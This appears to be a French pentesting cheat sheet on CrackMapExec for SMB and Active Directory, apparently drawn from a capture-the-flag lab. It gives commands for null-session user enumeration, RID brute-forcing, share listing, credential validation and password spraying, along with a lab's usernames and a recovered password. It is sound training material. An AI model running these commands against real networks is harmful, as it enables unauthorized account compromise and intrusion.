---
icon: network-wired
---

# CrackMapExec (outil SMB)

> CrackMapExec (CME) est un outil d'audit de sécurité post-exploitation conçu pour simplifier les tests d'infrastructure Active Directory. Il permet de gérer, d'exécuter et de tester des identifiants, de détecter des failles, et d'exécuter des commandes à distance sur des environnements Windows. CME est très utilisé en pentesting pour automatiser des tâches courantes sur des réseaux Microsoft.

### **Énumération des Systèmes**

Pour identifier les systèmes sur le réseau et découvrir le nom de domaine :

```bash
crackmapexec smb 10.10.10.10
```

Cela permet d'obtenir des informations sur le serveur SMB cible, notamment le domaine et les services disponibles.

<figure><img src="../../.gitbook/assets/image (1643).png" alt=""><figcaption></figcaption></figure>

#### Énumération Users

```bash
crackmapexec smb 10.10.10.10 -u '' -p '' --users
```

### **Validation des Identifiants**

Pour vérifier si un couple utilisateur/mot de passe est valide :

```bash
crackmapexec smb 10.10.10.10 -u '<user>' -p '<password>'
```

Si les identifiants sont corrects, CME confirmera l'accès au système cible.

<figure><img src="../../.gitbook/assets/image (1652).png" alt=""><figcaption></figcaption></figure>

### **Validation des Identifiants avec Accès Avancé (PWNED)**

Dans le cas où l'utilisateur appartient au groupe **Remote Management Users**, il peut se connecter directement au système cible. Pour valider ces identifiants :

```bash
crackmapexec smb 10.10.10.10 -u '<user>' -p '<password>'
```

Une réponse indiquant un accès PWNED signifie que l'utilisateur a des permissions élevées, permettant potentiellement une exécution à distance.

<figure><img src="../../.gitbook/assets/image (2103).png" alt=""><figcaption></figcaption></figure>

### **Exploration des Permissions**

Pour explorer les permissions et les partages réseau accessibles avec les identifiants fournis :

```bash
crackmapexec smb 10.10.10.10 -u '<user>' -p '<password>' --shares
```

Cela affiche les partages disponibles et les permissions associées à l'utilisateur.

<figure><img src="../../.gitbook/assets/image (1654).png" alt=""><figcaption></figcaption></figure>

### Attaque RID-Brute

#### Pour identifier les utilisateurs du domaine, nous lançons une attaque RID-Brute :

```bash
crackmapexec smb 10.10.11.35 -u 'Guest' -p "" --rid-brute
```

> Le paramètre `--rid-brute` est utilisé pour effectuer une **attaque par force brute** sur les **RID (Relative Identifiers)** des utilisateurs dans un domaine Windows. Un RID est une partie de l'identifiant unique d'un utilisateur dans un système Windows et est généralement utilisé pour identifier les comptes utilisateurs et les groupes

<figure><img src="../../.gitbook/assets/{2A5D72BB-3931-490A-A31B-C3A9D1B42C52}.png" alt=""><figcaption></figcaption></figure>

Voici la liste des utilisateurs trouvés :

```
Administrator
Guest
krbtgt
CICADA-DC$
john.smoulder
sarah.dantelia
michael.wrightson
david.orelious
emily.oscars
```

#### Validation des utilisateurs

Nous testons le mot de passe trouvé pour tous les utilisateurs :

```bash
crackmapexec smb 10.10.11.35 -u users.txt -p 'Cicada$M6Corpb*@Lp#nZp!8'
```

L'utilisateur **michael.wrightson** utilise ce mot de passe.

<figure><img src="../../.gitbook/assets/image (807).png" alt=""><figcaption></figcaption></figure>
